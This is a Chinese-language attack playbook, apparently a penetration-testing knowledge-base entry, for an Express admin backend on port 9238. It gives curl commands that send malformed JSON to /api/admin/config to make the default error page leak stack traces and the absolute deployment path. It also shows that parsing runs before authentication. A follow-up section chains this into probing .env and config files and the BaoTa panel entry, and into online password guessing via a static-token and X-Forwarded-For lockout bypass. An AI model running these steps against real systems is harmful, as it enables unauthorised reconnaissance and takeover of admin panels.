# Express 管理后台畸形 JSON → 默认错误页泄露部署路径与调用栈

## 前置条件
- 目标 9238/tcp 公网可达（命中过 /api/admin/* 单一静态口令后台时直接套用）。
- 无需任何账号或 X-Admin-Token。
- 本机有 HTTP 代理时必须 `--noproxy '*'` 直连。

## 步骤
1) 确认为 Express 后台：
```bash
curl -sS --noproxy '*' -D - -o /dev/null http://<HOST>:9238/admin
# 判据：200 + X-Powered-By: Express + Content-Length≈42KB
curl -sS --noproxy '*' http://<HOST>:9238/health
```
2) 畸形 JSON 触发未捕获异常：
```bash
curl -sS --noproxy '*' -i -X POST http://<HOST>:9238/api/admin/config \
  -H 'Content-Type: application/json' --data-binary '{'
# 或 --data-binary 'null'，以及非法 UTF-8 字节
```
3) 判据（任一成立即命中）：
- HTTP 400，Content-Type 为 text/html；
- 页面含 `SyntaxError` / `Unexpected end of JSON input`；
- 页面含 `at .../node_modules/body-parser/...`、`node_modules/express/...` 调用帧；
- 页面含应用部署绝对路径（本例 `/www/wwwroot/doubaoshenhe/`），可直接推出应用名与宝塔站点目录。

4) 对照（证明解析先于鉴权）：
```bash
curl -sS --noproxy '*' http://<HOST>:9238/api/admin/config
# 无 token → 401 {"code":401,"message":"管理口令不正确"}
```
400 而非 401 说明 express.json() 在鉴权中间件之前执行。

## 失败常见原因
- 目标已设 NODE_ENV=production：仍可能 400，但 body 只剩 `Bad Request`，无栈。
- 不是 Express/未用 express.json：返回 400 空 body 或 nginx 400，无 body-parser 帧。
- 前面有 nginx 拦截非法 JSON：先看响应头是 nginx 还是 X-Powered-By: Express。
- 路径不对：先从前端 JS 里提取真实 /api/admin/* 路由。

## 后续利用
- docroot 已知 → 探测同目录配置（.env、config.js）、宝塔面板入口与备份文件。
- 结合同后台 X-Admin-Token 单一静态口令 + XFF 锁定绕过，可在线验证口令（见 KB 条目 582）。